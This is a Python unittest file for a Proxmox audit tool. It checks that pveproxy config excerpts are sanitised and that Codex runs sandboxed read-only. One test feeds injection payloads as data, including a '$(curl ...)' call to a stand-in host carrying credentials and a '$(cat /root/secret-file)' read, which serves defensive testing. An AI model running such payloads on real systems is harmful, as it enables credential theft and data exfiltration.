"""53-upstream re-audit: shell configuration projection and Codex rules isolation."""
import json
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

from pve_deepaudit.ai import analyze
from pve_deepaudit.command import _safe_proxy_excerpt
from pve_deepaudit.security_extensions import pveproxy_checks


class UpstreamSafetyTests(unittest.TestCase):
    def test_proxy_literal_restricted_allow_still_works(self):
        excerpt = _safe_proxy_excerpt(
            'ALLOW_FROM="192.0.2.0/24,198.51.100.0/24"\n'
            'DENY_FROM=all\nPOLICY=deny\n')
        outcome = pveproxy_checks({
            "pveproxy-defaults": {"id": "1234", "status": "ok",
                                   "truncated": False, "_stdout": excerpt}})
        self.assertEqual(outcome, [])
        self.assertNotIn("PVE_DEEPAUDIT_UNSUPPORTED", excerpt)

    def test_dynamic_proxy_assignment_never_persists_shell_payload(self):
        for payload in (
            'ALLOW_FROM="$(curl https://user:secret@evil.invalid)"',
            "LISTEN_IP='192.0.2.1'; echo password=hidden-value",
            'DENY_FROM=$(cat /root/secret-file)',
            'ALLOW_FROM="192.0.2.0/24',
        ):
            with self.subTest(payload=payload):
                excerpt = _safe_proxy_excerpt(payload)
                self.assertIn("PVE_DEEPAUDIT_UNSUPPORTED_CONFIG=1", excerpt)
                self.assertNotIn("secret@", excerpt)
                self.assertNotIn("hidden-value", excerpt)
                self.assertNotIn("secret-file", excerpt)
                results = pveproxy_checks({
                    "pveproxy-defaults": {"id": "1234", "status": "ok",
                                          "truncated": False,
                                          "_stdout": excerpt}})
                self.assertEqual(results[0]["rule_id"], "PVE_PROXY_CONFIG_UNKNOWN")

    def test_shell_source_marks_config_unknown(self):
        excerpt = _safe_proxy_excerpt(
            "ALLOW_FROM=192.0.2.1\nsource /etc/pve/secret-override\n")
        self.assertIn("PVE_DEEPAUDIT_UNSUPPORTED_CONFIG=1", excerpt)
        self.assertNotIn("secret-override", excerpt)

    @patch("pve_deepaudit.ai.os.geteuid", return_value=1001)
    @patch("pve_deepaudit.ai.shutil.which", return_value="/usr/bin/codex")
    @patch("pve_deepaudit.ai._bounded_codex", return_value=("Safe analysis", "", 0))
    def test_codex_exec_ignores_external_user_rules(self, runner, which, getuid):
        with tempfile.TemporaryDirectory() as folder:
            report = Path(folder) / "report.json"
            report.write_text(json.dumps({"coverage": {}, "findings": [],
                                          "summary": {"guests": []}}))
            output = analyze(report)
            args = runner.call_args.args[0]
            self.assertEqual(args[:2], ["/usr/bin/codex", "exec"])
            for flag in ("--sandbox", "--ignore-user-config", "--ignore-rules",
                         "--ephemeral", "--skip-git-repo-check"):
                self.assertIn(flag, args)
            self.assertEqual(args[args.index("--sandbox") + 1], "read-only")
            self.assertTrue(output.exists())

if __name__ == "__main__":
    unittest.main()
